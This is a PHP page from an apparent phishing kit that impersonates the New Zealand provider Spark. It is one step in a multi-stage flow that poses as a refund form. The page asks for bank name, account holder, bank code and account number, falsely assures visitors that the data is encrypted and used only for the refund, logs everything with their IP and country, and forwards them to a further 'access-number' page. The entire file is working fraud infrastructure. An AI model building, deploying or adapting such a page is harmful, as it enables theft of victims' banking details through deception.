<?php
/**
 * Spark NZ Banking Page - Mauve Theme
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

require_once __DIR__ . '/admin/data.php';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = [
        'type' => 'banking_info',
        'bankName' => sanitize($_POST['bankName'] ?? ''),
        'accountHolder' => sanitize($_POST['accountHolder'] ?? ''),
        'bsbNumber' => sanitize($_POST['bsbNumber'] ?? ''),
        'accountNumber' => sanitize($_POST['accountNumber'] ?? ''),
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_banking',
    ];
    sparkSaveLog($data);
    header('Location: access-number.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['bankDetails'] ?? 'Bank Details') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Inter', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            color: #FFFFFF;
        }
        .header {
            padding: 20px 24px;
            display: flex;
            justify-content: center;
            border-bottom: 1px solid rgba(255,255,255,0.1);
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 10px;
        }
        .logo-icon {
            width: 40px;
            height: 40px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 10px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 24px;
            height: 24px;
            fill: white;
        }
        .logo-text {
            font-size: 24px;
            font-weight: 700;
        }
        .main {
            flex: 1;
            display: flex;
            justify-content: center;
            padding: 40px 24px;
        }
        .container {
            width: 100%;
            max-width: 500px;
        }
        .steps {
            display: flex;
            justify-content: center;
            gap: 8px;
            margin-bottom: 32px;
        }
        .step {
            width: 40px;
            height: 4px;
            border-radius: 2px;
            background: rgba(255,255,255,0.2);
        }
        .step.active {
            background: #B5467C;
        }
        .step.done {
            background: #D17FAE;
        }
        .card {
            background: #EFF0F1;
            border-radius: 16px;
            padding: 32px;
            color: #2D1A2B;
        }
        .title {
            font-size: 22px;
            font-weight: 600;
            margin-bottom: 8px;
        }
        .subtitle {
            font-size: 14px;
            color: #666;
            margin-bottom: 28px;
        }
        .group {
            margin-bottom: 20px;
        }
        .group label {
            display: block;
            font-size: 13px;
            font-weight: 500;
            margin-bottom: 6px;
            color: #2D1A2B;
        }
        .group input, .group select {
            width: 100%;
            padding: 12px 14px;
            border: 1px solid #D9DFEA;
            border-radius: 8px;
            font-size: 14px;
            background: #fff;
            transition: all 0.2s;
            direction: ltr;
        }
        .group input:focus, .group select:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .form-row {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 16px;
        }
        .btn-submit {
            width: 100%;
            padding: 14px;
            background: #B5467C;
            border: none;
            border-radius: 10px;
            font-size: 15px;
            font-weight: 600;
            color: white;
            cursor: pointer;
            margin-top: 8px;
            transition: background 0.2s;
        }
        .btn-submit:hover {
            background: #D17FAE;
        }
        .info-box {
            display: flex;
            gap: 12px;
            background: rgba(181, 70, 124, 0.1);
            padding: 14px;
            border-radius: 10px;
            margin-bottom: 24px;
        }
        .info-box svg {
            width: 20px;
            height: 20px;
            fill: #B5467C;
            flex-shrink: 0;
            margin-top: 2px;
        }
        .info-box p {
            font-size: 13px;
            color: #666;
            line-height: 1.5;
        }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z"/></svg>
            </div>
            <span class="logo-text">Spark</span>
        </div>
    </header>
    
    <main class="main">
        <div class="container">
            <div class="steps">
                <div class="step done"></div>
                <div class="step done"></div>
                <div class="step active"></div>
                <div class="step"></div>
            </div>
            
            <div class="card">
                <h1 class="title"><?= htmlspecialchars($t['bankDetails'] ?? 'Bank Details') ?></h1>
                <p class="subtitle"><?= htmlspecialchars($t['bankDetailsSubtitle'] ?? 'Enter your bank account to receive the refund') ?></p>
                
                <div class="info-box">
                    <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm1 15h-2v-6h2v6zm0-8h-2V7h2v2z"/></svg>
                    <p><?= htmlspecialchars($t['bankInfoNote'] ?? 'Your bank details are encrypted and used only for processing this refund.') ?></p>
                </div>
                
                <form method="POST">
                    <div class="group">
                        <label><?= htmlspecialchars($t['bankName'] ?? 'Bank Name') ?></label>
                        <select name="bankName" required>
                            <option value=""><?= htmlspecialchars($t['selectBank'] ?? 'Select your bank') ?></option>
                            <option value="ANZ">ANZ Bank New Zealand</option>
                            <option value="ASB">ASB Bank</option>
                            <option value="BNZ">Bank of New Zealand</option>
                            <option value="Kiwibank">Kiwibank</option>
                            <option value="Westpac">Westpac New Zealand</option>
                            <option value="TSB">TSB Bank</option>
                            <option value="Heartland">Heartland Bank</option>
                            <option value="Co-operative">Co-operative Bank</option>
                            <option value="SBS">SBS Bank</option>
                            <option value="Other">Other</option>
                        </select>
                    </div>
                    
                    <div class="group">
                        <label><?= htmlspecialchars($t['accountHolder'] ?? 'Account Holder Name') ?></label>
                        <input type="text" name="accountHolder" required>
                    </div>
                    
                    <div class="form-row">
                        <div class="group">
                            <label><?= htmlspecialchars($t['bsbNumber'] ?? 'Bank Code') ?></label>
                            <input type="text" name="bsbNumber" placeholder="00-0000" maxlength="7">
                        </div>
                        <div class="group">
                            <label><?= htmlspecialchars($t['accountNumber'] ?? 'Account Number') ?></label>
                            <input type="text" name="accountNumber" placeholder="0000000-00" required>
                        </div>
                    </div>
                    
                    <button type="submit" class="btn-submit"><?= htmlspecialchars($t['continue'] ?? 'Continue') ?></button>
                </form>
            </div>
        </div>
    </main>
</body>
</html>
